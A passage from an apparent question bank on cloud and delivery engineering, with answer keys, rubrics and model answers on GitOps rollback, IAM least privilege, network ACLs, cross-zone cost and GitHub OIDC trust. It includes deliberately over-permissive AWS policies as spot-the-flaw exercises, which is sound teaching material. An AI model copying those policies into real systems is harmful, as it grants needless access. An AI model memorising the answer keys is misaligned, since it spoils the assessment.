        correction: 'Synced means the live objects match Git. Health checks, smoke tests and metrics show whether the release works.',
      },
    ],
    modelAnswer:
      'CI builds and tests one image and records the digest. It then opens a pull request in the config repository for staging; merging it lets the staging agent pull and apply it. Once staging is synced, healthy and the smoke tests pass, a second pull request moves the same digest to production, and its approval is the production gate. The production agent applies it while we watch the rollback criteria, and if they trip, reverting that commit is the rollback.',
    followUps: [
      {
        prompt: 'Two changes are merged to the application repository within ten minutes. How do you stop the second from reaching production before the first has been verified, or overtaking it?',
        difficulty: 'advanced',
        keyPoints: [
          'Promotion pull requests carry a specific digest, so each is reviewed on its own',
          'Only one promotion per environment at a time, for example by serialising the automation',
          'A later digest supersedes an earlier one only after its own staging verification',
          'Release notes or the PR description list every commit between the old and new digest',
        ],
        modelAnswer:
          'Each promotion names one digest, so nothing moves implicitly. I serialise promotions per environment, so the bot opens at most one production pull request at a time, and a newer digest replaces an older one only once it has passed staging itself. The pull request lists the commits between the running digest and the new one, so the reviewer sees that promoting the second change also ships the first.',
      },
    ],
    prerequisites: ['Image digests', 'Pull requests and review', 'GitOps reconciliation'],
    versions: [],
    references: [
      { title: 'OpenGitOps: GitOps principles', url: 'https://opengitops.dev/', kind: 'spec' },
      { title: 'Argo CD documentation: Overview', url: 'https://argo-cd.readthedocs.io/en/stable/', kind: 'official' },
      { title: 'Kubernetes documentation: Images (image digests)', url: 'https://kubernetes.io/docs/concepts/containers/images/', kind: 'official' },
    ],
    estimatedSeconds: 90,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'explanation', 'references', 'claims'],
      fingerprint: '64b19ac296068ddc',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-017',
    tags: ['gitops', 'rollback', 'git-revert', 'schema-migration', 'side-effects'],
    difficulty: 'advanced',
    format: 'case-study',
    interaction: 'open',
    title: 'What reverting the release commit will and will not undo',
    prompt:
      'The `invoicing` service is deployed with Argo CD from a configuration repository; automated sync and self-heal are on, pruning is off. Release 2.4.0 was one commit in that repository. It changed the image digest and added a `PreSync` hook Job that ran a migration: add `tax_region` with a default, backfill it, and drop the column `legacy_vat_code`. Version 2.4.0 also emails each new invoice to the customer and publishes `InvoiceIssued` events in a new v2 format; version 2.3.x reads `legacy_vat_code`.\n\nForty minutes after the release, invoice totals are wrong for one country. The on-call engineer proposes `git revert` of the release commit. What will the revert restore, what will it not, and what do you do instead or as well? Then say what you would change so that the next rollback is a safe revert.',
    rubric: [
      { id: 'restores', text: 'States that the revert restores the desired state in Git (the previous digest and manifests), which the agent applies, so the 2.3.x pods come back', weight: 2, level: 'must' },
      { id: 'schema', text: 'Explains that the migration is not undone: the dropped column and its data are gone, so 2.3.x, which reads it, would fail; the revert alone makes things worse', weight: 3, level: 'must' },
      { id: 'side-effects', text: 'Notes that sent emails and published v2 events cannot be recalled; consumers may already hold v2 events and wrong invoices exist', weight: 3, level: 'must' },
      { id: 'decision', text: 'Proposes a decision based on the data: roll forward with a fix (or turn the feature off) if possible, or restore the column from backup or point-in-time recovery before any revert, and plan corrections for affected invoices', weight: 2, level: 'senior' },
      { id: 'tool-behaviour', text: 'Notes tool behaviour: with automated sync the rollback is a Git change rather than an Argo CD rollback, and without pruning anything 2.4.0 added stays in the cluster', weight: 1, level: 'senior' },
      { id: 'prevention', text: 'Prevention: expand and contract across releases (never drop in the release that stops reading), backward-compatible events, feature flags for new side effects, migrations as their own reviewed step', weight: 3, level: 'staff' },
      { id: 'rehearsal', text: 'Treats rollback as a tested capability: rollback criteria defined in advance and a rollback rehearsed in staging for releases with migrations', weight: 1, level: 'staff' },
    ],
    redFlags: [
      'Assumes git revert restores the database',
      'Reverts immediately without checking whether 2.3.x can run against the current schema',
      'Ignores the emails and events already sent',
      'Proposes disabling Argo CD and editing the cluster by hand as the fix',
    ],
    explanation:
      'A Git revert changes the **desired state**. With automated sync, Argo CD applies it: the Deployment goes back to the 2.3.x digest. Argo CD documents that its own rollback feature cannot be used on an application with automated sync, so the commit is indeed the way to roll back in this setup. Pruning is off, so anything 2.4.0 added that the previous commit does not declare stays unless deleted on purpose. The hook Job also stays: with no deletion policy set, Argo CD assumes `BeforeHookCreation`, which deletes a hook resource only before the hook is created again.\n\nWhat Git cannot undo:\n\n- **The schema and the data.** The migration dropped `legacy_vat_code`. Reverting the manifest does not run any reverse migration, and the values are gone from the live database. Version 2.3.x reads that column, so the revert would replace wrong totals for one country with failures for every invoice.\n- **External side effects.** Emails have been delivered. `InvoiceIssued` v2 events are in the topic and possibly processed by consumers that expect v1.\n\nA sound response first stops the harm with the smallest change: a fix rolled forward, or a feature flag that disables the wrong calculation. If a return to 2.3.x is needed, the column must come back first, restored from a backup or point-in-time recovery into a side table and copied back, and only then is the revert safe. Wrong invoices and their emails need a correction process; event consumers need to handle the v2 events already published.\n\nThe lasting fix is to make reverts boring: expand and contract across releases (the drop ships one or more releases after nothing reads the column), events that stay compatible in both directions, new side effects behind flags, and migrations as their own reviewed, separately applied change.',
    productionImplications:
      'GitOps makes code and configuration rollbacks cheap and auditable, which tempts teams to assume every rollback is a revert. Releases that change data, send messages or call external systems are one-way doors. Mark them in the pull request, require a rollback plan that says what happens to data and side effects, and rehearse the rollback in staging. A `PreSync` migration hook couples the schema change to the deploy; many teams prefer to run migrations as their own pipeline step or their own commit, so they can be reviewed and timed separately.',
    misconceptions: [
      {
        claim: 'In GitOps, reverting the commit restores the system to the previous state.',
        correction: 'It restores the declared state of the objects the agent manages. Database contents, messages already sent and changes in external systems are not in Git.',
      },
      {
        claim: 'Argo CD\'s rollback button is the safest way to roll back.',
        correction: 'With automated sync enabled, Argo CD does not allow its rollback; the change has to be made in Git, which also keeps Git as the source of truth.',
      },
    ],
    modelAnswer:
      'The revert puts the previous digest back in Git and Argo CD will roll the pods back, but that is all it does. It will not bring back legacy_vat_code: the migration dropped it, so 2.3.x would start failing on every invoice. It cannot unsend the emails or recall the v2 events either. So I would not revert first. I would stop the harm with the smallest forward change, a fix or a flag that turns off the new calculation for that country. If we really need 2.3.x, I restore the column from point-in-time recovery first and only then revert. Separately we correct the wrong invoices and check the consumers of the v2 events. For next time: the drop belongs in a later release than the one that stops reading the column, events stay compatible both ways, new side effects go behind flags, and releases with migrations get a rehearsed rollback.',
    followUps: [
      {
        prompt: 'The team asks for a rule of thumb: which releases can be rolled back by a revert alone?',
        difficulty: 'advanced',
        keyPoints: [
          'Those whose changes are all declared in Git and stateless: images, configuration, replicas',
          'Schema changes only if the previous version works with the new schema (the expand step)',
          'No irreversible external effects, or effects that the previous version tolerates',
          'The pull request states which category the release is in',
        ],
        modelAnswer:
          'A release can be reverted alone when everything it changed is declared in Git and stateless, like images, configuration and replica counts, and when any schema change it made is an expand step that the previous version tolerates. As soon as it removes or rewrites data, or sends messages and calls other systems in a new way, the revert covers only part of it. I would make the author say which kind of release it is in the pull request, and require a written rollback plan for the second kind.',
      },
    ],
    prerequisites: ['Expand and contract migrations', 'Point-in-time recovery', 'GitOps reconciliation'],
    versions: [{ tech: 'Argo CD', range: 'stable documentation as of 2026-12-14' }],
    references: [
      { title: 'Argo CD documentation: Automated Sync Policy (prune, self-heal, rollback)', url: 'https://argo-cd.readthedocs.io/en/stable/user-guide/auto_sync/', kind: 'official' },
      { title: 'Argo CD documentation: Sync Phases and Waves (hooks and hook deletion policies)', url: 'https://argo-cd.readthedocs.io/en/stable/user-guide/sync-waves/', kind: 'official' },
      { title: 'Martin Fowler: ParallelChange (expand and contract)', url: 'https://martinfowler.com/bliki/ParallelChange.html', kind: 'article' },
      { title: 'The Site Reliability Workbook, chapter 16: Canarying Releases', url: 'https://sre.google/workbook/canarying-releases/', kind: 'book' },
    ],
    estimatedSeconds: 540,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['rubric', 'explanation', 'references', 'claims'],
      fingerprint: '9e628546156ec0ef',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-018',
    tags: ['iam', 'least-privilege', 'aws', 'policy-review'],
    difficulty: 'intermediate',
    format: 'identify-bug',
    interaction: 'line-select',
    title: 'A permissions policy for a receipts worker',
    prompt:
      'The `receipts-worker` service reads uploaded files under `incoming/` in the bucket `example-receipts`, writes its results under `processed/` in the same bucket, and consumes jobs from the SQS queue `receipts-jobs` in `eu-west-1`, extending a message\'s visibility while it works on a long file. It needs nothing else. The identity-based policy below is attached to its role; it is constructed for this question, and `111122223333` stands for the account.\n\nSelect **every line that grants more than the service needs**.',
    snippet: {
      language: 'json',
      code: code`
        {
          "Version": "2012-10-17",
          "Statement": [
            {
              "Sid": "ReadIncoming",
              "Effect": "Allow",
              "Action": "s3:GetObject",
              "Resource": "arn:aws:s3:::example-receipts/incoming/*"
            },
            {
              "Sid": "WriteProcessed",
              "Effect": "Allow",
              "Action": "s3:*",
              "Resource": "arn:aws:s3:::example-receipts/processed/*"
            },
            {
              "Sid": "ConsumeJobs",
              "Effect": "Allow",
              "Action": ["sqs:ReceiveMessage", "sqs:DeleteMessage", "sqs:ChangeMessageVisibility"],
              "Resource": "arn:aws:sqs:eu-west-1:111122223333:*"
            }
          ]
        }
      `,
    },
    answer: [13, 20],
    lineNotes: {
      '7': 'Reading objects needs `s3:GetObject` on the object ARNs, which is what this statement grants, scoped to the `incoming/` prefix.',
      '14': 'The resource is correctly scoped to the `processed/` prefix. The problem in this statement is the action on line 13.',
      '19': 'All three actions are part of consuming: receive, delete after processing, and change visibility to keep a long job from reappearing to other consumers. No send or purge is granted.',
    },
    explanation:
      'Least privilege means the actions the task needs, on the resources it touches, and nothing else.\n\n- **Line 13** grants every S3 action on objects under `processed/`. Writing a result needs `s3:PutObject`. `s3:*` also allows deleting results, changing object ACLs or tags and reading other people\'s results, none of which the worker does. A compromised worker could destroy the output it is supposed to produce.\n- **Line 20** grants the consuming actions on every queue in the account and Region (`...:111122223333:*`). The worker consumes one queue, so the resource should be `arn:aws:sqs:eu-west-1:111122223333:receipts-jobs`. As written, it can read and delete messages from any other team\'s queue.\n\nThe statements on lines 4 to 9 and the action list on line 19 are already minimal. Changing visibility is a legitimate consumer action: SQS hides a received message for the visibility timeout (30 seconds by default) and makes it visible again if it is not deleted in time, so a worker that processes slowly extends it.',
    productionImplications:
      'Wildcards creep in when a policy is written to "make the error go away". Generate a first policy from what the service actually does (IAM Access Analyzer can draft one from CloudTrail activity), review it like code, and validate it in CI. Keep one role per service so a policy describes one workload. Resource-level scoping also limits what a stolen credential can do, which matters more than the action count.',
    misconceptions: [
      {
        claim: 'Scoping the resource is enough; the action list does not matter much.',
        correction: 'Actions decide what can be done to the resources in scope. `s3:*` on a prefix includes deleting and re-permissioning everything in it.',
      },
      {
        claim: 'An account-wide wildcard on queues is harmless because the service only knows its own queue URL.',
        correction: 'Policies limit what a credential can do, not what the honest code intends to do. Queue names are easy to list or guess for anyone holding the credential.',
      },
    ],
    modelAnswer:
      'Two lines. Line 13 gives s3:* on the processed prefix when the worker only writes there, so it should be s3:PutObject; as written, the role can also delete or re-permission every result. Line 20 scopes the queue actions to every queue in the account and Region instead of receipts-jobs. The read statement is fine, and change-visibility is a normal consumer action for long jobs.',
    followUps: [
      {
        prompt: 'The worker runs on EC2 today with an access key in an environment file. How do you give it this policy without a long-lived key?',
        difficulty: 'intermediate',
        keyPoints: [
          'Attach the policy to an IAM role and the role to the instance through an instance profile',
          'The SDK picks up temporary credentials delivered by the platform; no key on disk',
          'Delete the old access key after checking it is no longer used',
        ],
        modelAnswer:
          'I attach the policy to a role and give the instance that role through an instance profile. AWS delivers temporary credentials for the role to the instance, and the SDK finds them on its own, so nothing is stored on disk. Then I check the old key\'s last-used information and delete it.',
      },
    ],
    prerequisites: ['IAM roles and policies', 'Amazon S3 and SQS basics'],
    versions: [],
    references: [
      { title: 'AWS IAM User Guide: Policies and permissions in AWS Identity and Access Management', url: 'https://docs.aws.amazon.com/IAM/latest/UserGuide/access_policies.html', kind: 'official' },
      { title: 'AWS IAM User Guide: Security best practices in IAM', url: 'https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html', kind: 'official' },
      { title: 'Amazon SQS Developer Guide: Amazon SQS visibility timeout', url: 'https://docs.aws.amazon.com/AWSSimpleQueueService/latest/SQSDeveloperGuide/sqs-visibility-timeout.html', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'explanation', 'references', 'claims'],
      fingerprint: 'b56693012b6f51d8',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-019',
    tags: ['vpc', 'network-acl', 'security-groups', 'nat-gateway', 'network-diagnosis'],
    difficulty: 'advanced',
    format: 'logs-metrics',
    interaction: 'single',
    title: 'A worker in a private subnet cannot reach an external API',
    prompt:
      'A worker instance in the private subnet `private-a` of an AWS VPC must call `https://api.payments.example`. The call times out. A bastion host in the public subnet `public-a` of the same VPC reaches the API without trouble, and the load balancer\'s health checks to the worker on port 8080 succeed. The worker has no public IPv4 address. The configuration and the command output below are constructed for this question.\n\nWhat is the most likely cause?',
    exhibits: [
      {
        id: 'routes',
        kind: 'table',
        title: 'Subnets and route tables (VPC 10.20.0.0/16, all in zone a)',
        columns: ['Subnet', 'CIDR', 'Route table', 'Routes', 'Network ACL'],
        rows: [
          ['public-a', '10.20.0.0/24', 'rt-public', '10.20.0.0/16 → local; 0.0.0.0/0 → igw-1', 'default (allows all)'],
          ['private-a', '10.20.10.0/24', 'rt-private-a', '10.20.0.0/16 → local; 0.0.0.0/0 → nat-a (NAT gateway in public-a)', 'acl-private'],
        ],
      },
      {
        id: 'acl',
        kind: 'table',
        title: 'acl-private rules',
        columns: ['Direction', 'Rule', 'Protocol', 'Ports', 'Source or destination', 'Action'],
        rows: [
          ['inbound', '100', 'TCP', '8080', '10.20.0.0/16', 'ALLOW'],
          ['inbound', '*', 'all', 'all', '0.0.0.0/0', 'DENY'],
          ['outbound', '100', 'all', 'all', '0.0.0.0/0', 'ALLOW'],
          ['outbound', '*', 'all', 'all', '0.0.0.0/0', 'DENY'],
        ],
      },
      {
        id: 'sg',
        kind: 'table',
        title: 'Security group sg-worker (attached to the worker)',
        columns: ['Direction', 'Protocol', 'Ports', 'Source or destination'],
        rows: [
          ['inbound', 'TCP', '8080', 'sg-alb'],
          ['outbound', 'all', 'all', '0.0.0.0/0'],
        ],
      },
      {
        id: 'shell',
        kind: 'code',
        language: 'plaintext',
        title: 'On the worker (constructed output)',
        code: code`
          $ getent hosts api.payments.example
          203.0.113.40    api.payments.example
          $ curl -sS --max-time 10 https://api.payments.example/health
          curl: (28) Connection timed out after 10001 milliseconds
        `,
      },
    ],
    options: [
      {
        id: 'nacl-return',
        text: 'The network ACL of private-a drops the replies: it allows inbound traffic only on port 8080 from the VPC, and replies from the API arrive on the worker\'s ephemeral port.',
        rationale:
          'Correct. Network ACLs are stateless: a reply is a new packet that must match an inbound rule. The SYN leaves through outbound rule 100, the SYN-ACK from 203.0.113.40 to an ephemeral port hits the inbound DENY, and the connection times out. Add an inbound rule for TCP 1024-65535 from 0.0.0.0/0, or rely on the security group alone.',
      },
      {
        id: 'sg-return',
        text: 'The worker\'s security group allows inbound traffic only on 8080, so responses from the API on port 443 are rejected before they reach the process.',
        rationale:
          'Security groups are stateful: the response to a request the instance sent is allowed regardless of the inbound rules. sg-worker\'s outbound rule allows the request, so the security group is not the obstacle.',
      },
      {
        id: 'route-igw',
        text: 'The private route table should send 0.0.0.0/0 to igw-1 like the public one does, because a NAT gateway only translates traffic that is already routed to the internet gateway.',
        rationale:
          'An instance without a public address cannot use an internet gateway directly; that is why private subnets route to a NAT gateway, which sits in a public subnet whose own route goes to the internet gateway. The routes shown are the standard layout and the bastion confirms the public side works.',
      },
      {
        id: 'nat-placement',
        text: 'The NAT gateway sits in public-a; it has to be in private-a with the instances it serves, otherwise their packets never reach it and time out.',
        rationale:
          'A zonal public NAT gateway is created in a public subnet and is reached through the private subnet\'s route table. Placing it in the private subnet would leave it without a route to the internet gateway. (A regional NAT gateway needs no subnet at all, which still does not put it in private-a.)',
      },
      {
        id: 'dns',
        text: 'Name resolution fails because the ACL blocks UDP 53 to the VPC resolver, so curl never learns the API\'s address and gives up at the timeout.',
        rationale:
          'getent resolved the name, so DNS works. AWS also documents that network ACLs do not filter DNS requests to the Route 53 Resolver.',
      },
    ],
    answer: 'nacl-return',
    explanation:
      'Follow one connection.\n\n1. The worker sends a SYN from 10.20.10.x, port ~40000, to 203.0.113.40:443. The route table sends it to nat-a; outbound ACL rule 100 lets it leave the subnet; the security group allows all outbound.\n2. The NAT gateway rewrites the source to its own address and sends the packet out through the internet gateway. The API answers.\n3. The NAT gateway translates the reply back to the worker\'s address and port. It enters private-a with source 203.0.113.40 and a destination port around 40000.\n4. acl-private is stateless. Inbound rule 100 matches only TCP 8080 from 10.20.0.0/16, so the reply falls through to the DENY. The SYN-ACK never arrives, and curl times out.\n\nThe security group would have allowed the reply, because security groups are stateful. The health checks work because they arrive on 8080 from inside the VPC, and their replies leave through an outbound rule that allows everything. The bastion works because public-a uses the default ACL.\n\nFix: add an inbound ACL rule allowing TCP on the ephemeral range (1024-65535) from 0.0.0.0/0, or, if the ACL adds no value over the security groups, return the subnet to an ACL that allows all and keep filtering in security groups.',
    productionImplications:
      'A timeout, rather than a refusal, points at something dropping packets silently: a stateless ACL, a missing route or a firewall. VPC Flow Logs show REJECT records for the dropped replies, which is the fastest proof. Teams that add network ACLs as a second layer usually forget return traffic on ephemeral ports; if you use them, template the ephemeral rule and test outbound connectivity from every private subnet after each change.',
    misconceptions: [
      {
        claim: 'If the outbound rules allow a connection, the replies are allowed too.',
        correction: 'That holds for security groups, which are stateful. Network ACLs evaluate each packet on its own, so replies need an inbound rule.',
      },
      {
        claim: 'A private subnet reaches the internet by routing to the internet gateway.',
        correction: 'A subnet with a direct route to an internet gateway is by definition public. Private subnets reach out through a NAT device.',
      },
    ],
    modelAnswer:
      'It is the network ACL on the private subnet. ACLs are stateless, so the reply from the API is a separate inbound packet, from the API\'s address to the worker\'s ephemeral port, and acl-private only allows inbound 8080 from inside the VPC. The SYN goes out, the SYN-ACK is dropped and curl times out. The security group is stateful, so it is not the problem, and DNS works because getent resolved. I would add an inbound rule for TCP 1024 to 65535 or drop the custom ACL, and confirm with flow logs, which will show the rejected replies.',
    followUps: [
      {
        prompt: 'The workers move to three zones, with one NAT gateway in zone a. What breaks when zone a fails, and what do you change?',
        difficulty: 'advanced',
        keyPoints: [
          'A zonal NAT gateway lives in one zone; instances in other zones lose outbound internet access when that zone fails',
          'One NAT gateway per zone, with each private subnet routing to the gateway in its own zone',
          'Or a regional NAT gateway, which AWS now offers and which expands across zones',
          'Same-zone routing also avoids cross-zone traffic charges',
        ],
        modelAnswer:
          'A zonal NAT gateway is in one zone, so if zone a goes down, workers in b and c lose outbound access even though they are healthy. AWS recommends a NAT gateway per zone with each private subnet routing to its own zone\'s gateway; it also offers a regional NAT gateway that expands across zones by itself. Keeping traffic in its zone also avoids paying for cross-zone traffic.',
      },
    ],
    prerequisites: ['Stateful and stateless filtering', 'NAT', 'TCP connection setup'],
    versions: [],
    references: [
      { title: 'Amazon VPC User Guide: Control subnet traffic with network access control lists', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/vpc-network-acls.html', kind: 'official' },
      { title: 'Amazon VPC User Guide: Control traffic to your AWS resources using security groups', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/vpc-security-groups.html', kind: 'official' },
      { title: 'Amazon VPC User Guide: NAT gateways', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/vpc-nat-gateway.html', kind: 'official' },
      { title: 'Amazon VPC User Guide: NAT gateway basics', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/nat-gateway-basics.html', kind: 'official' },
      { title: 'Amazon VPC User Guide: Subnets for your VPC', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/configure-subnets.html', kind: 'official' },
    ],
    estimatedSeconds: 150,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'distractors', 'explanation', 'references', 'claims'],
      fingerprint: '55a004fb3d441c93',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-020',
    tags: ['cloud-cost', 'cross-zone-traffic', 'availability-zones', 'estimation'],
    difficulty: 'intermediate',
    format: 'estimation',
    interaction: 'numeric',
    title: 'The monthly cost of traffic between zones',
    prompt:
      'The `checkout` service runs the same number of instances in each of three zones of one region and calls the `pricing` service, which also runs the same number of instances in each zone. Client-side load balancing spreads calls evenly over **all** pricing instances, regardless of zone. On average there are **1,500 calls per second**, and each call moves **40 KB** in total (request and response together).\n\nFor this question only, assume an **illustrative price of 0.02 dollars per GB** for traffic that crosses a zone boundary inside the region, counting each byte once, and nothing for traffic within a zone. This is not any provider\'s current price. Use decimal units (1 GB = 1,000,000 KB) and a 30-day month.\n\nWhat does the cross-zone traffic between the two services cost per month, in illustrative dollars?',
    unit: 'illustrative dollars per month',
    expected: 2073.6,
    fullWithinPct: 5,
    partialWithinFactor: 1.25,
    explanation:
      'Work out the volume, then the share that crosses zones.\n\n1. Bytes per second: 1,500 calls × 40 KB = 60,000 KB/s = 0.06 GB/s.\n2. Seconds in 30 days: 30 × 86,400 = 2,592,000 s.\n3. Monthly volume: 0.06 × 2,592,000 = 155,520 GB.\n4. Cross-zone share: a caller in zone a picks a pricing instance uniformly over three zones, so 1 call in 3 stays in its zone and 2 in 3 cross. 155,520 × 2/3 = 103,680 GB.\n5. Cost: 103,680 × 0.02 = **2,073.60 illustrative dollars per month**.\n\nForgetting the two-thirds gives 3,110.40, half again too much; counting every call as crossing is the usual mistake. With zone-aware routing (prefer pricing instances in the caller\'s zone, fall back to others when they are unhealthy) almost all of this disappears while the service keeps instances in all three zones.',
    productionImplications:
      'Cross-zone traffic is easy to miss because each call is cheap and nothing in the application shows it. It grows with chattiness and payload size, and it multiplies across every pair of services that load-balance zone-blindly, including databases with readers in other zones and Kafka clients reading from leaders in another zone. Real prices differ by provider, by region and by service, and some providers charge both the sending and the receiving side; read the current pricing page before estimating. Zone-aware routing keeps the redundancy and removes most of the cost, but needs enough capacity per zone to absorb the local load.',
    misconceptions: [
      {
        claim: 'Spreading every call across all zones is free resilience.',
        correction: 'Spreading instances across zones gives resilience; spreading each call across zones mostly adds latency and traffic charges. Prefer the local zone and fail over across zones.',
      },
      {
        claim: 'Traffic inside one region costs nothing.',
        correction: 'Providers commonly charge for traffic between zones of a region. Check the provider\'s current pricing; the figure in this question is illustrative only.',
      },
    ],
    modelAnswer:
      'Fifteen hundred calls of 40 KB is 60 MB a second, or about 155,500 GB over a 30-day month. With even spreading over three zones, two calls in three leave the caller\'s zone, so about 103,700 GB crosses zones; at the illustrative two cents per GB that is roughly 2,070 dollars a month. Zone-aware routing would remove most of it without giving up the three-zone layout.',
    followUps: [
      {
        prompt: 'You switch on zone-aware routing. What new failure mode must you plan for?',
        difficulty: 'advanced',
        keyPoints: [
          'Load per zone now follows the callers\' distribution; an unbalanced caller fleet overloads one zone\'s pricing instances',
          'Each zone needs capacity for its own peak, or the router must spill over to other zones under load',
          'Health-based fallback so a zone with failed instances does not drop calls',
        ],
        modelAnswer:
          'Each zone\'s pricing instances now serve only the callers in that zone, so if checkout is unbalanced, or one zone loses half its pricing instances, that zone overloads while the others idle. I would size each zone for its own peak, and make the routing fall back to other zones when local instances are unhealthy or saturated, accepting the cross-zone cost only then.',
      },
    ],
    prerequisites: ['Availability zones', 'Load balancing'],
    versions: [],
    references: [
      { title: 'AWS Data Exports User Guide: Understanding data transfer charges', url: 'https://docs.aws.amazon.com/cur/latest/userguide/cur-data-transfers-charges.html', kind: 'official' },
      { title: 'Elastic Load Balancing User Guide: How Elastic Load Balancing works (cross-zone load balancing)', url: 'https://docs.aws.amazon.com/elasticloadbalancing/latest/userguide/how-elastic-load-balancing-works.html', kind: 'official' },
    ],
    estimatedSeconds: 150,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'explanation', 'references', 'claims'],
      fingerprint: '27d74b0c2090bb1c',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-021',
    tags: ['oidc', 'workload-identity', 'github-actions', 'iam', 'trust-policy'],
    difficulty: 'advanced',
    format: 'identify-bug',
    interaction: 'line-select',
    title: 'The trust policy of a production deployment role',
    prompt:
      'The repository `example-org/orders` (created before July 15, 2026, never renamed or transferred, and not opted in to immutable subject claims, so its OIDC subject claims use the `repo:ORG/REPO:...` format) deploys to production from a job that uses the GitHub environment `production`, which requires a reviewer. The job assumes the AWS role `orders-prod-deploy` through GitHub\'s OIDC provider; no AWS key is stored in GitHub. The organisation has about 200 other repositories. The role\'s trust policy below is constructed for this question.\n\nSelect the **one line** that lets far more workflows assume the production role than intended.',
    snippet: {
      language: 'json',
      code: code`
        {
          "Version": "2012-10-17",
          "Statement": [
            {
              "Effect": "Allow",
              "Principal": {
                "Federated": "arn:aws:iam::111122223333:oidc-provider/token.actions.githubusercontent.com"
              },
              "Action": "sts:AssumeRoleWithWebIdentity",
              "Condition": {
                "StringEquals": {
                  "token.actions.githubusercontent.com:aud": "sts.amazonaws.com"
                },
                "StringLike": {
                  "token.actions.githubusercontent.com:sub": "repo:example-org/*"
                }
              }
            }
          ]
        }
      `,
    },
    answer: [15],
    lineNotes: {
      '7': 'The principal is GitHub\'s OIDC provider registered in the account: correct for federation.',
      '9': 'Web identity federation uses this action: correct.',
      '12': 'Checking the audience is what GitHub\'s AWS guide shows. It is necessary but says nothing about which repository is asking.',
      '14': 'StringLike is what makes the wildcard on line 15 work, but the operator is fine with a value that has no wildcard; the value is the problem. With an exact subject, StringEquals is the natural choice.',
    },
    explanation:
      'The subject condition decides **which workflows** may assume the role, and `repo:example-org/*` matches any subject that starts with the organisation name: every repository, every branch and tag, every pull request workflow and every environment. Anyone who can push a workflow to any of the 200 repositories can get production credentials.\n\nGitHub\'s subject formats make a precise condition easy. A job that references an environment gets `repo:ORG/REPO:environment:NAME`, so the condition should be `"StringEquals": { "token.actions.githubusercontent.com:sub": "repo:example-org/orders:environment:production" }`. Combined with the environment\'s required reviewers and branch rules, only an approved job from that repository can reach the role.\n\nGitHub notes that repositories created after July 15, 2026, or renamed, transferred or opted in since, use an immutable subject format that includes owner and repository IDs (`repo:OWNER@ID/REPO@ID:...`); a trust policy for such a repository has to use that form.',
    productionImplications:
      'OIDC removes stored keys but moves the security decision into the trust policy, where a loose condition is easy to miss in review. Review trust policies like firewall rules: one role per repository and environment, exact subject matches, and IAM Access Analyzer or a CI policy check that rejects wildcard subjects on production roles. The role\'s permissions policy should still be least privilege, because the trust condition decides who gets in and the permissions decide what they can do once inside.',
    misconceptions: [
      {
        claim: 'OIDC federation is secure by itself because no long-lived secret exists.',
        correction: 'The token is only as narrow as the trust policy\'s conditions. A wildcard subject hands production credentials to every workflow that matches.',
      },
      {
        claim: 'Checking the audience claim restricts which repository can assume the role.',
        correction: 'The audience says the token was minted for AWS STS. The subject (or other repository claims) says which workflow asked for it.',
      },
    ],
    modelAnswer:
      'Line 15. The subject condition repo:example-org/* matches every repository in the organisation, every branch and every pull request workflow, so any of 200 repositories could assume the production deployment role. I would make it StringEquals on repo:example-org/orders:environment:production, so only jobs that run in the protected production environment of that repository qualify, and the reviewer requirement on that environment becomes part of the control.',
    followUps: [
      {
        prompt: 'What can an attacker do with a stolen OIDC-issued session for this role, compared with a stolen long-lived access key with the same permissions?',
        difficulty: 'advanced',
        keyPoints: [
          'Both allow everything the role\'s permissions policy grants while they are valid',
          'The session expires (minutes to hours); the access key works until someone notices and revokes it',
          'Session use is tied to a role session name and visible in CloudTrail with the assuming identity',
          'Reducing permissions and session duration limits both; only federation removes the standing secret',
        ],
        modelAnswer:
          'While it is valid, the session can do everything the role allows, just like the key. The difference is time and traceability: the session expires on its own after a short time, while a leaked access key works from anywhere until someone revokes it, which in practice can be months. Assumed-role activity is also logged with the session that assumed it. So federation shrinks the window, and least privilege on the role shrinks what fits in that window.',
      },
    ],
    prerequisites: ['OAuth and OpenID Connect tokens', 'IAM roles', 'GitHub environments'],
    versions: [{ tech: 'GitHub Actions OIDC', range: 'as documented on 2026-12-14', note: 'Repositories created after July 15, 2026, and older ones renamed or transferred after that date or opted in, use an immutable subject format with owner and repository IDs.' }],
    references: [
